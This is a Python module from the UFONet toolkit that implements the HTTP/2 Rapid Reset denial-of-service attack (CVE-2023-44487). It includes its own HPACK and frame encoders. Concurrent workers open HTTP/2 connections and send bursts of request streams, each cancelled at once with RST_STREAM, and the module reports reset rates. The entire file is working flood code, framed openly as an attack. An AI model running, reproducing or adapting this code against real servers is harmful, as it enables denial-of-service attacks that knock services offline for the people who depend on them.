#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Native HTTP/2 Rapid Reset module for UFONet (CVE-2023-44487).

This is a self-contained native implementation of the HTTP/2 Rapid Reset
technique.  It uses a small, bounded HPACK/frame encoder and has no external
binary, bridge, or framework dependency.

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

This file is part of UFONet and is distributed under the GNU General Public
License version 3 or later.
"""
from __future__ import annotations

import select
import socket
import ssl
import struct
import threading
from typing import List, Optional, Tuple

from core.mods._http_attack import (
    AttackError,
    AttackStats,
    DEFAULT_CONNECT_TIMEOUT,
    MAX_CONCURRENCY,
    MAX_DURATION,
    ResolvedTarget,
    SocketRegistry,
    bounded_float,
    bounded_int,
    close_socket,
    connect_resolved,
    effective_concurrency,
    format_rate,
    make_tls_context,
    parse_target,
    resolve_target,
    run_bounded_workers,
)

H2_PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
FRAME_DATA = 0x00
FRAME_HEADERS = 0x01
FRAME_RST_STREAM = 0x03
FRAME_SETTINGS = 0x04
FLAG_ACK = 0x01
FLAG_END_STREAM = 0x01
FLAG_END_HEADERS = 0x04
RST_STREAM_CANCEL = 8
MAX_BURST_SIZE = 10000


def encode_hpack_integer(value: int, prefix_bits: int) -> bytes:
    """Encode an HPACK integer using the requested prefix size."""
    if value < 0:
        raise AttackError("HPACK integer cannot be negative")
    if not 1 <= prefix_bits <= 8:
        raise AttackError("HPACK prefix size must be between 1 and 8")
    prefix_max = (1 << prefix_bits) - 1
    if value < prefix_max:
        return bytes((value,))
    output = bytearray((prefix_max,))
    value -= prefix_max
    while value >= 128:
        output.append((value & 0x7F) | 0x80)
        value >>= 7
    output.append(value)
    return bytes(output)


def encode_hpack_string(value: str) -> bytes:
    """Encode a non-indexed HPACK string literal."""
    raw = value.encode("utf-8")
    return encode_hpack_integer(len(raw), 7) + raw


def encode_request_headers(
    scheme: str,
    path: str,
    authority: str,
    user_agent: str = "UFONet-HTTP2-Rapid/1.0",
) -> bytes:
    """Encode a GET request using HPACK static-table names only."""
    output = bytearray()
    output.append(0x82)  # :method GET
    output.append(0x87 if scheme == "https" else 0x86)  # :scheme
    if path == "/":
        output.append(0x84)  # :path /
    else:
        output.append(0x04)  # :path, literal without indexing
        output.extend(encode_hpack_string(path))
    output.append(0x01)  # :authority, literal without indexing
    output.extend(encode_hpack_string(authority))
    output.append(0x00)  # literal without indexing, new name
    output.extend(encode_hpack_string("user-agent"))
    output.extend(encode_hpack_string(user_agent))
    return bytes(output)


def encode_frame(frame_type: int, flags: int, stream_id: int, payload: bytes = b"") -> bytes:
    """Encode one HTTP/2 frame with a bounded payload length."""
    if not 0 <= frame_type <= 0xFF:
        raise AttackError("invalid HTTP/2 frame type")
    if not 0 <= flags <= 0xFF:
        raise AttackError("invalid HTTP/2 frame flags")
    if not 0 <= stream_id <= 0x7FFFFFFF:
        raise AttackError("invalid HTTP/2 stream id")
    if len(payload) > 0xFFFFFF:
        raise AttackError("HTTP/2 frame payload is too large")
    return (
        struct.pack(">I", len(payload))[1:]
        + bytes((frame_type, flags))
        + struct.pack(">I", stream_id)
        + payload
    )


def encode_rst_stream(stream_id: int) -> bytes:
    """Encode RST_STREAM(CANCEL)."""
    return encode_frame(
        FRAME_RST_STREAM,
        0x00,
        stream_id,
        struct.pack(">I", RST_STREAM_CANCEL),
    )


class HTTP2RAPID(object):
    """Create and immediately reset HTTP/2 streams in configurable bursts."""

    def __init__(
        self,
        concurrency: int = 32,
        timeout: float = DEFAULT_CONNECT_TIMEOUT,
        burst_size: int = 50,
        delay_ms: int = 0,
        strict_tls: bool = True,
        allow_private: bool = False,
    ) -> None:
        self.concurrency = effective_concurrency(
            bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY)
        )
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        self.burst_size = bounded_int(
            burst_size,
            "burst size",
            1,
            MAX_BURST_SIZE,
        )
        self.delay_ms = bounded_int(delay_ms, "burst delay", 0, 60000)
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)

    @staticmethod
    def _drain_server_frames(
        sock: socket.socket,
        buffer: bytearray,
    ) -> None:
        """Drain readable server frames and acknowledge its SETTINGS frame."""
        try:
            readable, _writable, _exceptional = select.select([sock], [], [], 0)
        except (OSError, ValueError):
            return
        if not readable:
            return
        try:
            data = sock.recv(65536)
        except (OSError, ssl.SSLError):
            return
        if not data:
            return
        buffer.extend(data)
        while len(buffer) >= 9:
            length = int.from_bytes(buffer[0:3], "big")
            frame_end = 9 + length
            if len(buffer) < frame_end:
                break
            frame_type = buffer[3]
            flags = buffer[4]
            del buffer[:frame_end]
            if frame_type == FRAME_SETTINGS and not (flags & FLAG_ACK):
                try:
                    sock.sendall(encode_frame(FRAME_SETTINGS, FLAG_ACK, 0))
                except OSError:
                    return

    def _worker(
        self,
        worker_id: int,
        stop_event: threading.Event,
        stats: AttackStats,
        resolved: ResolvedTarget,
        socket_registry: SocketRegistry,
    ) -> None:
        tls_context = (
            make_tls_context(self.strict_tls, alpn_protocols=("h2",))
            if resolved.target.use_ssl
            else None
        )
        hpack = encode_request_headers(
            resolved.target.scheme,
            resolved.target.path,
            resolved.target.authority,
        )
        stream_id = 1

        while not stop_event.is_set():
            sock: Optional[socket.socket] = None
            buffer = bytearray()
            try:
                sock = connect_resolved(
                    resolved,
                    timeout=self.timeout,
                    tls_context=tls_context,
                )
                socket_registry.register(sock)
                if tls_context is not None:
                    selected = sock.selected_alpn_protocol()
                    if selected != "h2":
                        raise AttackError(
                            "server did not negotiate HTTP/2 via ALPN (selected %r)"
                            % selected
                        )
                stats.increment("connections_ok")
                sock.sendall(
                    H2_PREFACE + encode_frame(FRAME_SETTINGS, 0x00, 0)
                )

                while not stop_event.is_set():
                    burst = bytearray()
                    stream_ids: List[int] = []
                    for _ in range(self.burst_size):
                        if stop_event.is_set():
                            break
                        burst.extend(
                            encode_frame(
                                FRAME_HEADERS,
                                FLAG_END_HEADERS | FLAG_END_STREAM,
                                stream_id,
                                hpack,
                            )
                        )
                        # Pair each HEADERS frame with RST_STREAM immediately;
                        # deferring all resets until the end of the burst weakens
                        # the rapid create/cancel behavior this module targets.
                        burst.extend(encode_rst_stream(stream_id))
                        stream_ids.append(stream_id)
                        stream_id += 2
                        if stream_id > 0x7FFFFFFF:
                            raise AttackError("HTTP/2 stream id space exhausted")

                    if not stream_ids:
                        break
                    sock.sendall(bytes(burst))
                    stats.increment("streams_created", len(stream_ids))
                    stats.increment("streams_reset", len(stream_ids))
                    self._drain_server_frames(sock, buffer)
                    if self.delay_ms and stop_event.wait(self.delay_ms / 1000.0):
                        break
            except Exception:
                stats.increment("connection_errors")
            finally:
                socket_registry.unregister(sock)
                close_socket(sock)
                if not stop_event.is_set():
                    stats.increment("reconnects")
                    stop_event.wait(0.05)

    def attacking(self, target: str, duration: int) -> bool:
        """Run the Rapid Reset flood for a bounded duration."""
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        parsed = parse_target(target)
        resolved = resolve_target(parsed, allow_private=self.allow_private)

        print(
            "[Info] [AI] [HTTP2RAPID] Ready: %s://%s%s (%ds, %d connections, "
            "%d streams/burst)"
            % (
                parsed.scheme,
                parsed.authority,
                parsed.path,
                run_seconds,
                self.concurrency,
                self.burst_size,
            )
        )

        socket_registry = SocketRegistry()

        def worker(
            worker_id: int,
            stop_event: threading.Event,
            stats: AttackStats,
        ) -> None:
            self._worker(worker_id, stop_event, stats, resolved, socket_registry)

        stats, elapsed = run_bounded_workers(
            worker,
            self.concurrency,
            run_seconds,
            name="UFONet-HTTP2RAPID",
            socket_registry=socket_registry,
        )
        snapshot = stats.snapshot()
        created = snapshot.get("streams_created", 0)
        reset = snapshot.get("streams_reset", 0)
        connections_ok = snapshot.get("connections_ok", 0)
        print(
            "[Info] [AI] [HTTP2RAPID] Complete: connections=%d streams=%d "
            "resets=%d rate=%.0f rst/s"
            % (connections_ok, created, reset, format_rate(reset, elapsed))
        )
        return True


__all__ = [
    "HTTP2RAPID",
    "encode_frame",
    "encode_hpack_integer",
    "encode_hpack_string",
    "encode_request_headers",
    "encode_rst_stream",
]
